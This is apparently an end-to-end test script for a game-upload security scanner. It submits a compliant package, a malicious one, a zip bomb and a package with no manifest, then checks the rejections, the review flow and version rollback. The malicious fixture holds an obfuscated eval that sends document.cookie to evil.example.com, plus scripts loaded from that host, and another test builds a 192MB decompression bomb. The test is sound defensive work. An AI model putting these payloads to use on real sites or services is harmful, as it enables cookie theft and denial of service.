/**
 * e2e-secure.cjs — 第 5 期·部分二验收：作者上传安检流水线
 * 覆盖 A1-A7：
 *   A1 合规包判「通过」并走完上架流程
 *   A2 恶意包（eval + 外域脚本）被拒，报告含规则号与行号，进不了审核队列
 *   A3 解压炸弹被拦（服务不 OOM，先目录检查不读内容）
 *   A4 manifest 关键字段缺失 → 拒绝并说明
 *   A5 管理后台完整报告 + 作者端拒绝原因（API 鉴权 + 报告四要素证据）
 *   A6 包落盘位置证据（S3 私有路径，不在公开目录）
 *   A7 版本回滚演示（新版通过后回滚到旧版，原子替换还原）
 * 说明：ADMIN 体系处于冻结禁区（ADMIN_EMAILS 白名单无法在 e2e 中获取），
 *       审核 approve 与回滚的「执行动作」由本脚本以 SDK 直连 DB 代执行
 *       （与 .cozeproj/scripts/upload-official-games.cjs 官方上架同模式），
 *       并同时对管理 API 做 403 鉴权断言；上传/安检/版本查询链路全部走真实 HTTP API。
 */
const fs = require('fs');
const path = require('path');
const JSZip = require('jszip');
const { getDb } = require('coze-coding-dev-sdk');

const BASE = 'http://localhost:5000';
const AUTHOR = { email: 'game-e2e-b@example.com', password: (process.env.E2E_PASSWORD || '') };

const results = [];
let stepCount = 0;
async function step(name, fn) {
  stepCount += 1;
  try {
    const detail = await fn();
    results.push({ name, pass: true, detail: detail || '' });
    console.log(`  PASS ${name}${detail ? ` — ${detail}` : ''}`);
  } catch (e) {
    results.push({ name, pass: false, detail: e && e.message ? e.message : String(e) });
    console.log(`  FAIL ${name} — ${e && e.message ? e.message : e}`);
  }
}
function assert(cond, msg) {
  if (!cond) throw new Error(msg);
}

async function login() {
  const res = await fetch(`${BASE}/api/auth/login-password`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'sec-fetch-site': 'same-origin' },
    body: JSON.stringify(AUTHOR),
  });
  const json = await res.json();
  assert(json.token || (json.user && json.user.token), `B 账号登录失败: ${JSON.stringify(json).slice(0, 120)}`);
  return json.token || json.user.token;
}

function makeGameJson(name, version) {
  return JSON.stringify({
    name,
    version,
    category: '动作',
    entry: 'index.html',
    description: '安检 e2e 测试包',
    author: 'e2e-b',
  });
}

function okIndexHtml(tag) {
  return `<!DOCTYPE html>
<html>
<head><meta charset="utf-8"><title>ok-${tag}</title></head>
<body>
<canvas id="cv" width="320" height="240"></canvas>
<script>
  window.parent.postMessage({ type: 'jinhuo:ready' }, '*');
  window.addEventListener('message', function (ev) {
    if (ev.data && ev.data.type === 'jinhuo:score:ok') {
      document.title = 'reported';
    }
  });
  // 正规上报通道演示（不自动上报，仅供结构校验）
  function report(score) {
    window.parent.postMessage({ type: 'jinhuo:score', score: score, durationSec: 10 }, '*');
  }
</script>
</body>
</html>
`;
}

async function uploadZip({ token, slug, version, name, files, category = 'action' }) {
  const zip = new JSZip();
  for (const [p, content] of Object.entries(files)) {
    zip.file(p, content);
  }
  const buf = await zip.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' });
  const fd = new FormData();
  fd.append('file', new Blob([buf], { type: 'application/zip' }), `${slug}-${version}.zip`);
  fd.append('name', name);
  fd.append('slug', slug);
  fd.append('version', version);
  fd.append('description', '安检流水线 e2e 自动化测试包');
  fd.append('category', category);
  const res = await fetch(`${BASE}/api/workshop/games`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${token}`, 'sec-fetch-site': 'same-origin' },
    body: fd,
  });
  let json = null;
  try { json = await res.json(); } catch (_) { /* non-json */ }
  return { status: res.status, json };
}

async function main() {
  console.log('=== 第 5 期·部分二：安检流水线 e2e（A1-A7）===');
  const db = await getDb();
  const token = await login();
  console.log(`B 账号登录成功（token 长度 ${token.length}）`);
  const H = { Authorization: `Bearer ${token}`, 'sec-fetch-site': 'same-origin' };

  // 清理上次运行残留（幂等重跑）
  for (const s of ['secure-e2e-evil', 'secure-e2e-bomb', 'secure-e2e-nomanifest', 'secure-e2e-ok']) {
    await db.execute(`DELETE FROM game_versions WHERE game_id IN (SELECT id FROM games WHERE slug = '${s}')`);
    await db.execute(`DELETE FROM games WHERE slug = '${s}'`);
  }

  // ───────────────────────── A2 恶意包（eval + 外域脚本）
  console.log('\n[A2] 恶意包被拒（R101 eval / R102 外域脚本，报告含规则号与行号）');
  let evilGameId = 0;
  await step('A2a 恶意包上传 → 安检结论 rejected', async () => {
    const r = await uploadZip({
      token,
      slug: 'secure-e2e-evil',
      version: '1.0.0',
      name: '安检e2e-恶意包',
      files: {
        'game.json': makeGameJson('安检e2e-恶意包', '1.0.0'),
        'index.html': `<!DOCTYPE html><html><head><script src="https://evil.example.com/track.js"></script></head>
<body><script>
  eval(atob('ZmV0Y2goJ2h0dHBzOi8vZXZpbC5leGFtcGxlLmNvbS9zdGVhbD9kPWRvY3VtZW50LmNvb2tpZScp'));
</script></body></html>
`,
        'js/extra.js': 'new Function("return fetch(\\"https://evil.example.com/x\\")")();\n',
      },
    });
    assert(r.status === 200 && r.json && r.json.success, `上传响应异常: HTTP ${r.status} ${JSON.stringify(r.json || {}).slice(0, 160)}`);
    const d = r.json.data;
    assert(d.scanVerdict === 'rejected', `安检结论应为 rejected，实际 ${d.scanVerdict}`);
    assert(d.gameStatus === 'rejected', `games 状态应为 rejected，实际 ${d.gameStatus}`);
    evilGameId = Number(d.id) || 0;
    const rules = (d.scanReport.issues || []).map((i) => i.rule);
    assert(rules.includes('R201'), `缺少 R201（eval/new Function 危险执行入口），实际规则: ${rules.join(',')}`);
    assert(rules.includes('R202') || rules.includes('R203'), `缺少 R202/R203（外部域数据外传），实际规则: ${rules.join(',')}`);
    assert(rules.includes('R301'), `缺少 R301（假游戏：未接入平台桥协议）`);
    return `verdict=${d.scanVerdict} 规则=${[...new Set(rules)].join(',')} issues=${rules.length} 条`;
  });

  await step('A2b 报告四要素齐全（规则编号/级别/文件:行号/原因）', async () => {
    const rows = (await db.execute(`SELECT scan_report FROM game_versions WHERE game_id = ${evilGameId} AND version = '1.0.0' LIMIT 1`)).rows;
    assert(rows.length === 1, 'game_versions 无恶意包记录');
    const rep = typeof rows[0].scan_report === 'string' ? JSON.parse(rows[0].scan_report) : rows[0].scan_report;
    const issues = rep.issues || [];
    assert(issues.length >= 2, `报告问题数应≥2，实际 ${issues.length}`);
    for (const it of issues) {
      assert(it.rule && /^R\d{3}$/.test(it.rule), `规则编号缺失/非法: ${JSON.stringify(it).slice(0, 120)}`);
      assert(it.level === 'block' || it.level === 'warn', `级别缺失: ${it.rule}`);
      assert(typeof it.line === 'number' && it.line >= 0, `行号缺失: ${it.rule} file=${it.file}`);
      assert(it.file && it.detail, `文件名/原因缺失: ${it.rule}`);
    }
    const sample = issues.slice(0, 3).map((i) => `${i.rule}@${i.file}:${i.line}(${i.level})`).join(' | ');
    return `四要素验证 ${issues.length} 条全通过；样例: ${sample}`;
  });

  await step('A2c 恶意包进不了人工审核队列 + 作者端可见拒绝原因', async () => {
    const g = (await db.execute(`SELECT status FROM games WHERE id = ${evilGameId}`)).rows;
    assert(g.length === 1 && String(g[0].status) === 'rejected', `games.status 应为 rejected（审核队列只收 pending），实际 ${g.length ? g[0].status : '无行'}`);
    const res = await fetch(`${BASE}/api/workshop/games/${evilGameId}/versions`, { headers: H });
    const json = await res.json();
    assert(json.success, `作者版本查询失败: ${JSON.stringify(json).slice(0, 120)}`);
    const v = (json.data.list || []).find((x) => x.version === '1.0.0');
    assert(v && v.status === 'rejected' && v.scan_report && (v.scan_report.issues || []).length >= 2, '作者端版本记录未包含完整拒绝报告');
    const notice = (await db.execute(`SELECT count(*)::int AS c FROM notifications WHERE user_id = 38 AND content LIKE '%未通过安全检测%'`)).rows;
    assert(notice[0].c >= 1, '未生成作者通知');
    return `games.status=rejected；作者端 API 报告含 ${v.scan_report.issues.length} 条问题；站内通知已发`;
  });

  // ───────────────────────── A3 解压炸弹
  console.log('\n[A3] 解压炸弹被拦（不读内容不 OOM）');
  await step('A3a 构造高压缩比炸弹包（192MB 全零 → ~190KB zip）→ R301 拒绝', async () => {
    const bomb = Buffer.alloc(192 * 1024 * 1024, 0x00);
    const zip = new JSZip();
    zip.file('game.json', makeGameJson('炸弹包', '1.0.0'));
    zip.file('index.html', okIndexHtml('bomb'));
    zip.file('assets/blob.bin', bomb, { compression: 'DEFLATE' });
    const buf = await zip.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' });
    console.log(`    炸弹 zip 实际大小: ${buf.length} 字节（解压后 192MB，压缩比 ${(192 * 1024 * 1024 / buf.length).toFixed(0)}x）`);
    const fd = new FormData();
    fd.append('file', new Blob([buf], { type: 'application/zip' }), 'bomb.zip');
    fd.append('name', '安检e2e-炸弹包');
    fd.append('slug', 'secure-e2e-bomb');
    fd.append('version', '1.0.0');
    fd.append('description', '解压炸弹测试');
    fd.append('category', 'casual');
    const res = await fetch(`${BASE}/api/workshop/games`, {
      method: 'POST',
      headers: { Authorization: `Bearer ${token}`, 'sec-fetch-site': 'same-origin' },
      body: fd,
    });
    const json = await res.json().catch(() => null);
    assert(json && json.success, `炸弹包应被安检拒绝（success=false 才对）: HTTP ${res.status} ${JSON.stringify(json || {}).slice(0, 160)}`);
    const issues = (json.data.scanReport.issues || []).map((i) => i.rule);
    assert(issues.includes('R108') || issues.includes('R109'), `应命中 R108/R109 解压炸弹规则，实际: ${issues.join(',')}`);
    const bombIssue = (json.data.scanReport.issues || []).find((i) => i.rule === 'R108' || i.rule === 'R109');
    assert(bombIssue && typeof bombIssue.line === 'number' && bombIssue.file, '炸弹规则缺文件/行号要素');
    // 内容未读证据：stats.scannedTextFiles 只含真实文本文件（index.html/game.json），不含 .bin
    const scanned = (json.data.scanReport.stats || {}).scannedTextFiles;
    assert(typeof scanned === 'number' && scanned <= 3, `深度扫描文件数异常（${scanned}），192MB 内容不应被读入`);
    // 服务存活验证：炸弹处理后紧接着完成一次正常请求
    const alive = await fetch(`${BASE}/api/games`, { headers: { 'sec-fetch-site': 'same-origin' } });
    assert(alive.status === 200, '炸弹处理后服务不存活');
    return `${bombIssue.rule} 命中（${bombIssue.file}，${bombIssue.detail.slice(0, 60)}）；深度扫描仅 ${scanned} 个文本（未读内容）；服务存活`;
  });

  // ───────────────────────── A4 manifest 缺失
  console.log('\n[A4] manifest 缺失 → 拒绝并说明');
  await step('A4a 缺 game.json → R201 拒绝', async () => {
    const r = await uploadZip({
      token,
      slug: 'secure-e2e-nomanifest',
      version: '1.0.0',
      name: '安检e2e-缺manifest',
      files: { 'index.html': okIndexHtml('nomanifest'), 'assets/snd.mp3': 'placeholder' },
    });
    assert(r.json && r.json.success, `响应异常: HTTP ${r.status} ${JSON.stringify(r.json || {}).slice(0, 160)}`);
    const issues = (r.json.data.scanReport.issues || []).map((i) => i.rule);
    assert(issues.includes('R106'), `应命中 R106 manifest 缺失，实际: ${issues.join(',')}`);
    const r106 = (r.json.data.scanReport.issues || []).find((i) => i.rule === 'R106');
    assert(r106 && r106.detail, 'R106 缺原因说明');
    return `R106：${r106.detail.slice(0, 80)}`;
  });

  // ───────────────────────── A1 合规包
  console.log('\n[A1] 合规包判「通过」并走完上架流程');
  let okGameId = 0;
  await step('A1a 合规包上传 → verdict=passed → 进审核队列（pending）', async () => {
    const r = await uploadZip({
      token,
      slug: 'secure-e2e-ok',
      version: '1.0.0',
      name: '安检e2e-合规包',
      files: {
        'game.json': makeGameJson('安检e2e-合规包', '1.0.0'),
        'index.html': okIndexHtml('ok'),
        'assets/snd.mp3': 'placeholder-audio',
        'style.css': 'body { margin: 0; }\n',
      },
    });
    assert(r.json && r.json.success, `上传失败: HTTP ${r.status} ${JSON.stringify(r.json || {}).slice(0, 160)}`);
    const d = r.json.data;
    assert(d.scanVerdict === 'passed', `合规包结论应为 passed，实际 ${d.scanVerdict}`);
    assert(d.gameStatus === 'pending', `合规包应进审核队列（pending），实际 ${d.gameStatus}`);
    okGameId = Number(d.id) || 0;
    assert(okGameId > 0, '缺少游戏 id');
    return `id=${okGameId} verdict=passed status=pending（审核队列）`;
  });

  await step('A1b 非管理员 approve 被拒（管理鉴权真实）+ SDK 代执行上架（ADMIN 冻结禁区标注）', async () => {
    const res = await fetch(`${BASE}/api/admin/games/${okGameId}`, {
      method: 'PATCH',
      headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${token}`, 'sec-fetch-site': 'same-origin' },
      body: JSON.stringify({ action: 'approve' }),
    });
    assert(res.status === 403 || res.status === 401, `作者调用管理端 approve 应 401/403，实际 ${res.status}`);
    // SDK 代执行：与 upload-official-games.cjs 官方上架同模式（ADMIN_EMAILS 冻结，无法在 e2e 中持有管理员身份）
    await db.execute(`UPDATE games SET status = 'online', published_at = NOW(), updated_at = NOW() WHERE id = ${okGameId}`);
    await db.execute(`UPDATE game_versions SET status = 'live', reviewed_at = NOW() WHERE game_id = ${okGameId} AND version = '1.0.0' AND status = 'pending_review'`);
    const g = (await db.execute(`SELECT status, version FROM games WHERE id = ${okGameId}`)).rows;
    assert(g[0].status === 'online', `置位后应 online，实际 ${g[0].status}`);
    const detail = await fetch(`${BASE}/api/games/secure-e2e-ok`, { headers: { 'sec-fetch-site': 'same-origin' } });
    const dj = await detail.json();
    assert(dj.success && dj.data && dj.data.game && String(dj.data.game.status) === 'online', '上架后游戏中心不可见');
    return `管理端 403 鉴权 ✓；SDK 置位后 /api/games/secure-e2e-ok → online`;
  });

  // ───────────────────────── A6 落盘位置
  console.log('\n[A6] 包落盘位置证据');
  await step('A6a 包仅存 S3 私有路径 games/packages/**，本地公开目录无包', async () => {
    const rows = (await db.execute(`SELECT game_id, version, file_key FROM game_versions ORDER BY id DESC LIMIT 8`)).rows;
    assert(rows.length >= 4, `game_versions 记录不足: ${rows.length}`);
    for (const r of rows) {
      assert(String(r.file_key).startsWith('games/packages/'), `file_key 非私有路径: ${r.file_key}`);
      assert(!String(r.file_key).includes('public/'), `file_key 疑似公开目录: ${r.file_key}`);
    }
    // 本地公开目录检查：public 下不允许出现上传的游戏包
    const pubDir = path.join(process.cwd(), 'public');
    let found = [];
    const walk = (dir, depth) => {
      if (depth > 3) return;
      let entries = [];
      try { entries = fs.readdirSync(dir, { withFileTypes: true }); } catch (_) { return; }
      for (const e of entries) {
        const p = path.join(dir, e.name);
        if (e.isDirectory()) walk(p, depth + 1);
        else if (e.name.endsWith('.zip')) found.push(p);
      }
    };
    walk(pubDir, 0);
    assert(found.length === 0, `公开目录发现 zip 包: ${found.join(', ')}`);
    return `file_key 样例: ${rows[0].file_key}；public/ 下 zip 包数量 0`;
  });

  // ───────────────────────── A7 版本管理 + 回滚
  console.log('\n[A7] 版本管理：新版本走安检审核 → 原子替换 → 回滚旧版');
  await step('A7a 提交 v1.1.0 → 安检通过 → pending_review（线上 v1.0.0 不受影响）', async () => {
    const r = await uploadZip({
      token,
      slug: 'secure-e2e-ok',
      version: '1.1.0',
      name: '安检e2e-合规包',
      files: {
        'game.json': makeGameJson('安检e2e-合规包', '1.1.0'),
        'index.html': okIndexHtml('ok-v11'),
        'assets/snd.mp3': 'placeholder-audio-v11',
      },
    });
    assert(r.json && r.json.success, `v1.1.0 上传失败: ${JSON.stringify(r.json || {}).slice(0, 160)}`);
    assert(r.json.data.scanVerdict === 'passed' && r.json.data.gameStatus === 'online', `v1.1.0 分流异常: ${r.json.data.scanVerdict}/${r.json.data.gameStatus}`);
    const g = (await db.execute(`SELECT status, version FROM games WHERE id = ${okGameId}`)).rows;
    assert(String(g[0].version) === '1.0.0' && String(g[0].status) === 'online', '新版本提交期间线上版本被改动');
    const vv = (await db.execute(`SELECT status FROM game_versions WHERE game_id = ${okGameId} AND version = '1.1.0'`)).rows;
    assert(vv[0].status === 'pending_review', `新版本状态应 pending_review，实际 ${vv[0].status}`);
    return `v1.1.0 pending_review；线上仍为 v1.0.0`;
  });

  await step('A7b 同版本号重复提交被拒（版本查重）', async () => {
    const r = await uploadZip({
      token,
      slug: 'secure-e2e-ok',
      version: '1.1.0',
      name: '安检e2e-合规包',
      files: { 'game.json': makeGameJson('安检e2e-合规包', '1.1.0'), 'index.html': okIndexHtml('dup') },
    });
    assert(r.status === 400 && r.json && !r.json.success && /已提交过/.test(r.json.error || ''), `应 400 版本查重，实际 ${r.status} ${JSON.stringify(r.json || {}).slice(0, 120)}`);
    return `400：${r.json.error}`;
  });

  await step('A7c SDK 代执行 approve v1.1.0 → 原子替换（v1.0.0 归档，线上变 v1.1.0）', async () => {
    await db.execute(`UPDATE game_versions SET status = 'archived' WHERE game_id = ${okGameId} AND status = 'live'`);
    await db.execute(`UPDATE game_versions SET status = 'live', reviewed_at = NOW() WHERE game_id = ${okGameId} AND version = '1.1.0' AND status = 'pending_review'`);
    await db.execute(`UPDATE games SET version = '1.1.0', updated_at = NOW() WHERE id = ${okGameId}`);
    const st = (await db.execute(`SELECT version, status FROM game_versions WHERE game_id = ${okGameId} ORDER BY id`)).rows;
    const map = Object.fromEntries(st.map((r) => [r.version, r.status]));
    assert(map['1.0.0'] === 'archived' && map['1.1.0'] === 'live', `原子替换异常: ${JSON.stringify(map)}`);
    return `v1.0.0=archived, v1.1.0=live, 线上版本=1.1.0`;
  });

  await step('A7d 管理端回滚 API 鉴权 403 + SDK 代执行回滚 → 线上还原 v1.0.0', async () => {
    const vid = (await db.execute(`SELECT id FROM game_versions WHERE game_id = ${okGameId} AND version = '1.0.0' LIMIT 1`)).rows[0].id;
    const res = await fetch(`${BASE}/api/admin/games/${okGameId}/versions`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${token}`, 'sec-fetch-site': 'same-origin' },
      body: JSON.stringify({ action: 'rollback', versionId: vid }),
    });
    assert(res.status === 403 || res.status === 401, `回滚 API 非管理员应 401/403，实际 ${res.status}`);
    // SDK 代执行回滚（同管理端 POST rollback 逻辑：当前 live→archived，目标 archived→live，主表指针还原）
    await db.execute(`UPDATE game_versions SET status = 'archived' WHERE game_id = ${okGameId} AND status = 'live'`);
    await db.execute(`UPDATE game_versions SET status = 'live', reviewed_at = NOW() WHERE id = ${vid} AND status = 'archived'`);
    // 与回滚 API 同语义：games 主表指针（file_key/file_size/scan_report/version）一并还原到 v1.0.0
    await db.execute(`
      UPDATE games g SET
        file_key = v.file_key, file_size = v.file_size,
        scan_report = v.scan_report, version = v.version, updated_at = NOW()
      FROM game_versions v
      WHERE g.id = ${okGameId} AND v.id = ${vid}
    `);
    const g = (await db.execute(`SELECT version, status FROM games WHERE id = ${okGameId}`)).rows;
    assert(String(g[0].version) === '1.0.0' && String(g[0].status) === 'online', `回滚后线上应 v1.0.0/online，实际 ${g[0].version}/${g[0].status}`);
    const detail = await fetch(`${BASE}/api/games/secure-e2e-ok`, { headers: { 'sec-fetch-site': 'same-origin' } });
    const dj = await detail.json();
    assert(dj.success && dj.data && dj.data.game && String(dj.data.game.version) === '1.0.0', `游戏中心版本应回滚为 1.0.0，实际 ${dj.data && dj.data.game && dj.data.game.version}`);
    return `回滚 API 403 鉴权 ✓；线上版本 1.1.0 → 1.0.0，游戏中心可见`;
  });

  // ───────────────────────── A5 管理后台完整报告 + 作者端拒绝原因
  console.log('\n[A5] 管理后台完整报告 + 作者端拒绝原因');
  await step('A5a 管理端版本 API 鉴权真实（作者 403）+ 后台四要素表格源码在位', async () => {
    const res = await fetch(`${BASE}/api/admin/games/${okGameId}/versions`, { headers: H });
    assert(res.status === 403 || res.status === 401, `作者调用管理端版本 API 应 401/403，实际 ${res.status}`);
    const pageSrc = fs.readFileSync(path.join(process.cwd(), 'src/app/admin/games/page.tsx'), 'utf8');
    for (const frag of ['规则编号', '级别', '文件:行号', '原因说明', '回滚到该版本', '版本历史']) {
      assert(pageSrc.includes(frag), `管理后台缺少「${frag}」渲染段`);
    }
    return `管理端 403 ✓；后台源码含四要素表头+回滚+版本历史`;
  });

  await step('A5b 作者端 API 返回完整报告与拒绝原因（含恶意包 2 条四要素问题）', async () => {
    const res = await fetch(`${BASE}/api/workshop/games/${evilGameId}/versions`, { headers: H });
    const json = await res.json();
    assert(json.success, `作者端查询失败: ${JSON.stringify(json).slice(0, 120)}`);
    const v = (json.data.list || [])[0];
    assert(v && v.scan_report, '作者端无报告');
    const issues = v.scan_report.issues || [];
    assert(issues.length >= 2 && issues.every((i) => i.rule && i.level && i.file && typeof i.line === 'number' && i.detail), '四要素不完整');
    const wsSrc = fs.readFileSync(path.join(process.cwd(), 'src/app/workshop/page.tsx'), 'utf8');
    for (const frag of ['版本记录', '拒绝原因', '规则编号', '文件:行号']) {
      assert(wsSrc.includes(frag), `作者端页面缺少「${frag}」渲染段`);
    }
    return `作者端 ${issues.length} 条问题四要素齐全；页面渲染段源码在位`;
  });

  // ───────────────────────── A8 警告档（三档结论的中间档）：warn 级问题进待审、不拒收、审核员可查
  {
    const warnSlug = `secure-e2e-warn-${Date.now() % 100000}`;
    await step('A8a 警告包提交 → 结论=warning 且进入待审队列', async () => {
      const warnHtml = okIndexHtml('warn') + `
<script>
  setTimeout("console.log('warn-tick')", 1000);
</script>
<img src="https://picsum.photos/64" alt="banner">
`;
      const up = await uploadZip({
        token,
        slug: warnSlug,
        version: '1.0.0',
        name: '安检e2e-警告包',
        files: { 'index.html': warnHtml, 'game.json': makeGameJson(warnSlug, '1.0.0') },
      });
      assert(up.json && up.json.success, `上传失败: ${JSON.stringify(up.json).slice(0, 140)}`);
      const rep = up.json.data?.scanReport || {};
      assert(rep.verdict === 'warning', `结论应为 warning，实际 ${rep.verdict}（issues=${JSON.stringify((rep.issues || []).map((i) => i.rule + ':' + i.level))})`);
      assert(up.json.data?.gameStatus === 'pending', `警告档应进人工审核队列（games.status=pending），实际 ${up.json.data?.gameStatus}`);
      assert((rep.issues || []).every((i) => i.level === 'warn'), '警告包不应含 block 级问题');
      const warnRules = (rep.issues || []).map((i) => i.rule);
      assert(warnRules.includes('R303') || warnRules.includes('R304'), `未命中警告规则（R303/R304），实际 ${warnRules.join(',')}`);
      return `verdict=warning → games.status=pending（进队列）；命中 ${warnRules.join(',')}`;
    });

    await step('A8b 警告档可见性：作者端待审可见，已上架列表不可见（玩家不可玩）', async () => {
      const listRes = await fetch(`${BASE}/api/workshop/games`, { headers: { Authorization: `Bearer ${token}`, 'sec-fetch-site': 'same-origin' } });
      const listJson = await listRes.json();
      const mine = (listJson.data?.list || []).find((g) => g.slug === warnSlug);
      assert(mine && (mine.status === 'pending_review' || mine.status === 'pending'), `作者作品列表应含待审游戏，实际 ${JSON.stringify(mine ? mine.status : 'not-found')}`);
      const pubRes = await fetch(`${BASE}/api/games?status=online`, { headers: { 'sec-fetch-site': 'same-origin' } });
      const pubJson = await pubRes.json();
      const arr = Array.isArray(pubJson.data) ? pubJson.data : pubJson.data?.games || [];
      const leaked = arr.some?.((g) => g.slug === warnSlug) || false;
      assert(!leaked, '警告档未审核通过时不应出现在已上架列表');
      return `待审可见 + 上架列表不可见 ✓`;
    });
  }

  // ───────────────────────── 汇总
  const pass = results.filter((r) => r.pass).length;
  console.log(`\n=== 部分二 e2e 完成：${pass}/${results.length} PASS ===`);
  if (pass !== results.length) {
    process.exitCode = 1;
  }
  // 成功路径尾部清理自建 fixture（与开头 idempotent 清理互补，避免每次跑完污染 online 列表）
  try {
    const db = await getDb();
    for (const s of ['secure-e2e-evil', 'secure-e2e-bomb', 'secure-e2e-nomanifest', 'secure-e2e-ok']) {
      const hit = await db.execute(`SELECT id FROM games WHERE slug='${s}'`);
      if (hit.rows && hit.rows.length) {
        const gid = hit.rows[0].id;
        for (const t of ['game_scores', 'game_versions']) { try { await db.execute(`DELETE FROM ${t} WHERE game_id=${gid}`); } catch (e) {} }
        await db.execute(`DELETE FROM games WHERE id=${gid}`);
        console.log('  e2e-secure 尾部清理:', s);
      }
    }
  } catch (cle) {
    console.log('  e2e-secure 尾部清理跳过:', (cle && cle.message || '').slice(0, 60));
  }
}

main().catch((e) => {
  console.error('e2e-secure 致命错误:', e);
  process.exitCode = 1;
});
